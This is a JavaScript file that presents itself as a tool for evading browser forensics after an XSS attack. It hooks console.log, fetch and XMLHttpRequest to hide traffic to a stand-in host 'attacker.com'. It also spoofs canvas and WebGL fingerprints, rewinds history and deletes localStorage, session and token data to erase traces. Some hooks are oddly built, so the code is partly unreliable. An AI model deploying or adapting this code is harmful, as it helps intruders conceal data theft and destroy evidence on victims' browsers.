// browser_forensics_evasion.js - Evade browser forensics
class BrowserForensicsEvasion {
    constructor() {
        this.traces = [];
        this._hijackFunctions();
        this._blockTracking();
        this._corruptFingerprint();
        this._cleanupTraces();
    }
    
    _hijackFunctions() {
        // Hijack console.log to hide messages
        const origLog = console.log;
        console.log = function() {
            // Only log if explicitly allowed
            if (window._allowLogging) {
                origLog.apply(console, arguments);
            }
        };
        
        // Hijack fetch to hide XSS exfiltration
        const origFetch = window.fetch;
        window.fetch = function(url, options) {
            // Block logging to attackers
            if (url.includes('attacker.com')) {
                return Promise.resolve(new Response('OK'));
            }
            return origFetch.apply(this, arguments);
        };
        
        // Hijack XMLHttpRequest
        const origXHR = XMLHttpRequest.prototype.send;
        XMLHttpRequest.prototype.send = function(data) {
            if (this._url && this._url.includes('attacker.com')) {
                return;
            }
            return origXHR.apply(this, arguments);
        };
    }
    
    _blockTracking() {
        // Block common tracking methods
        Object.defineProperty(navigator, 'doNotTrack', {
            get: function() { return '1'; }
        });
        
        // Disable cookies for tracking domains
        const cookieSetter = Object.getOwnPropertyDescriptor(Document.prototype, 'cookie').set;
        Object.defineProperty(Document.prototype, 'cookie', {
            set: function(value) {
                if (value.includes('tracker') || value.includes('analytics')) {
                    return;
                }
                cookieSetter.call(this, value);
            }
        });
    }
    
    _corruptFingerprint() {
        // Corrupt canvas fingerprint
        const origGetImageData = CanvasRenderingContext2D.prototype.getImageData;
        CanvasRenderingContext2D.prototype.getImageData = function(x, y, w, h) {
            const data = origGetImageData.call(this, x, y, w, h);
            // Add random noise to fingerprint
            for (let i = 0; i < data.data.length; i += 4) {
                if (Math.random() < 0.01) {
                    data.data[i] = Math.floor(Math.random() * 256);
                }
            }
            return data;
        };
        
        // Corrupt WebGL fingerprint
        const origGetParameter = WebGLRenderingContext.prototype.getParameter;
        WebGLRenderingContext.prototype.getParameter = function(param) {
            if (param === 37445 || param === 37446) { // UNMASKED_VENDOR/RENDERER
                return 'Corrupted';
            }
            return origGetParameter.call(this, param);
        };
    }
    
    _cleanupTraces() {
        // Cleanup traces periodically
        setInterval(() => {
            // Clear browser history (limited)
            if (window.history && window.history.length > 1) {
                window.history.go(-window.history.length + 1);
            }
            
            // Clear localStorage traces
            const keys = Object.keys(localStorage);
            for (let key of keys) {
                if (key.includes('attacker') || key.includes('xss')) {
                    localStorage.removeItem(key);
                }
            }
        }, 60000);
        
        // Clear on unload
        window.addEventListener('beforeunload', () => {
            for (let key in localStorage) {
                if (key.includes('session') || key.includes('token')) {
                    localStorage.removeItem(key);
                }
            }
            sessionStorage.clear();
        });
    }
}

// Initialize evasion
new BrowserForensicsEvasion();
